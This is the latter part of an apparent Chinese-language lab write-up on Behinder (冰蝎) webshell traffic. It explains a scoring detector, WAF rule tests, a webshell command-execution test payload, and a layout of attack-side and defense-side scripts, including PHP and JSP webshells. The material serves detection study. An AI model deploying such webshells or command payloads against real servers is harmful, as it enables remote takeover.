  避免"看起来像 base64 其实不是"的请求混进来
- `len(raw) % 16 == 0`：AES 分组是 16 字节，密文长度必然是 16 的倍数。
  这是判断"是不是 AES 加密"的一个侧信道特征，**不需要解密就能看出来**
- `try/except + pass`：解码失败就跳过这条特征，不打断程序

```python
# F5: 脚本端点 + 非表单结构
if re.search(r"\.(php|jsp|aspx?)$", target) and "=" not in body:
```

- `\.(php|jsp|aspx?)$`：以 `.php` / `.jsp` / `.asp` / `.aspx` 结尾。
  `aspx?` 里的 `?` 表示前一个字符 `x` 可选
- `"=" not in body`：正常表单 body 是 `a=b&c=d`，含 `=`；
  冰蝎的 base64 块不含 `=`（除非 padding 在结尾出现 1~2 个，
  但不会出现在中间）。这是个弱信号，所以只给 20 分

#### `main()` 的两个场景

```python
# 场景 A：真实冰蝎请求
payload = b'@error_reporting(0);system("echo BHB_MARKER");'
body = enc(payload)
h_beh = {"User-Agent": UA_POOL[0], "Accept": ACCEPT, ...}
status, resp = send(url, body, h_beh)
t_beh, hits_beh = score_request(h_beh, body, "/uploads/shell.php")
```

先真发一次请求（不是纯构造），再拿**同一个 headers/body** 去打分。
这样验证的是"真实流量能被这套特征抓到"。

```python
# 场景 B：正常业务对照
normal_body = base64.b64encode(b"hello world, ...").decode()
h_norm = {"User-Agent": "Mozilla/5.0 (iPhone...)", "Accept": "*/*", ...}
t_norm, hits_norm = score_request(h_norm, normal_body, "/api/upload")
```

故意造一个"也是 base64 上传"的正常请求，验证它不会被误判。
这是评分制设计的精髓——**不能只看一条特征就拦**。

```python
assert t_beh >= 100, "冰蝎请求应该被拦截"
assert t_norm < 100, "正常请求不应被拦截"
```

- `assert`：断言。条件为 False 就抛 `AssertionError` 让脚本失败。
  相当于内嵌的测试用例，跑一遍就知道规则还灵不灵
- 实测结果：场景 A = 130 分，场景 B = 25 分，都符合预期

#### 踩坑记录

- 文档注释开头写"正常 base64 上传只有 F1(25)+F2(30)=55"，
  但实测正常请求的 body 解码后长度不一定是 16 的倍数，所以实际只命中 F1（25 分）。
  这说明**注释里的推演值和实测值要分开看**，跑出来多少就是多少

### 4.6 tools/verify_behinder.py —— WAF 规则验证

这个脚本在 waf-lab 项目里，不在靶场目录。它验证我们加的 3030/3031 规则。

#### 逐段拆

```python
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
```

- `__file__`：当前脚本路径。`os.path.abspath()` 转绝对路径，
  两次 `dirname` 从 `tools/verify_behinder.py` 退到项目根目录
- `sys.path.insert(0, ROOT)`：把项目根加进模块搜索路径，
  才能 `import waf.rules`。**踩坑**：最初只写了一次 dirname，
  指向 `tools/`，报 `ModuleNotFoundError: No module named 'waf'`

```python
from waf.rules import RuleSet
from waf.normalize import extract_payloads
from waf.httpmsg import RawRequest     # 注意：RawRequest 在 httpmsg，不在 normalize
```

`RawRequest` 的导入位置踩过坑——一开始从 `normalize` 导，报 `ImportError`。
实际的请求对象定义在 `waf/httpmsg.py`。

```python
req = RawRequest("POST", "/uploads/shell.php", "HTTP/1.1", hl,
                 body.encode(), ("10.0.0.1", 44444))
result = rs.scan(extract_payloads(req))
```

- `RawRequest` 的参数：`method, target, version, header_list, body(bytes), client(ip,port)`
- `extract_payloads(req)`：把原始请求拆成若干"片段"（path / header.user-agent / body ...）
- `rs.scan(...)`：**返回 `ScanResult` 对象，不是列表**。
  踩坑：一开始直接 `for h in result` 报 `TypeError: 'ScanResult' object is not iterable`。
  正确的是 `result.hits`（命中列表）、`result.score`（总分）、`result.action`（pass/log/block）

```python
for h in result.hits:
    rid = int(h.to_dict()['rule'])
```

- `Hit` 对象用 `to_dict()['rule']` 取规则号，取出来是**字符串** `'3030'`，
  所以外面套 `int()` 转成整数再比较
- 踩坑：一开始用 `h.rule_id`，但 `Hit` 类只有 `rule/target/view/matched` 四个属性，
  没有 `rule_id`。用 `to_dict()` 最稳妥

三个场景的断言逻辑：
- 冰蝎默认 UA+Accept → 3030 和 3031 都命中（80 分）
- 改了 UA → 只有 3031（45 分），证明 UA 特征可绕过、Accept 更稳定
- 正常浏览器 → 零命中（0 分），证明零误报

### 4.7 五个脚本的调用关系

```
gen_shell.py  ──生成──►  shell.php（服务端，部署在 PHP 容器里）
                              ▲
                              │ 加密通信
behinder_client.py ──POST──────┘
        │
        └── 用 openssl 做 AES（subprocess）

behinder_client_jsp.py ──POST──► shell.jsp ──加载──► Cmd.class（java/payload/ 编译出来）

analyze_traffic.py ──发同样的请求──► 打分验证（独立的检测侧脚本）

verify_behinder.py ──不联网──► 读 default.rules + 构造 RawRequest ──► 验证规则
```

关键理解：
- 前三个脚本是**攻击侧**（生成 shell、发加密请求）
- 后两个是**防御侧**（分析流量、验证规则）
- 攻击侧和防御侧通过"同一种流量"耦合——这正是本靶场"攻防闭环"的含义

---

## 文件说明

```
Behinder_v4.0.5/        冰蝎客户端（jar + data.db 协议库）
javafx-sdk-17.0.2/      JavaFX 17（会崩，仅保留记录）
javafx-sdk-21.0.2/      JavaFX 21（修复 NSTrackingRectTag 崩溃）
gen_shell.py            生成 PHP shell（模板 + 密钥）
behinder_client.py      PHP 协议客户端（stdlib，完整加密响应）
behinder_client_jsp.py  JSP 协议客户端（stdlib，class 字节码）
java/payload/Cmd.java   自写的 Java 命令执行 payload
java/payload/Cmd.class  编译好的 class（major 52，Java 8 兼容）
protocol_php.txt        从 data.db 导出的 PHP 传输协议
analyze_traffic.py      流量特征分析 + 评分制验证
php/www/uploads/shell.php   PHP webshell
java/webapps/ROOT/shell.jsp JSP webshell
```

## 重置与排障

```bash
docker compose -p behinder-php -f php/compose.yml down
docker compose -p behinder-tomcat -f java/compose.yml down
```

常见问题：
- **Docker 报 `all predefined address pools have been fully subnetted`**：
  本机 172.16-31 网段被其他靶场占满了。本靶场用 10.99.0.0/24 和 10.99.1.0/24 规避。
- **浏览器访问 shell 空白**：正常，`@error_reporting(0)` + GET 无 body。
- **JSP 报 `ClassFormatError: Truncated class file`**：payload 用 `javac --release 8` 重编。
- **GUI 崩 `NSTrackingRectTag`**：JavaFX 版本太老，换 21.0.2 或装完整 JDK。
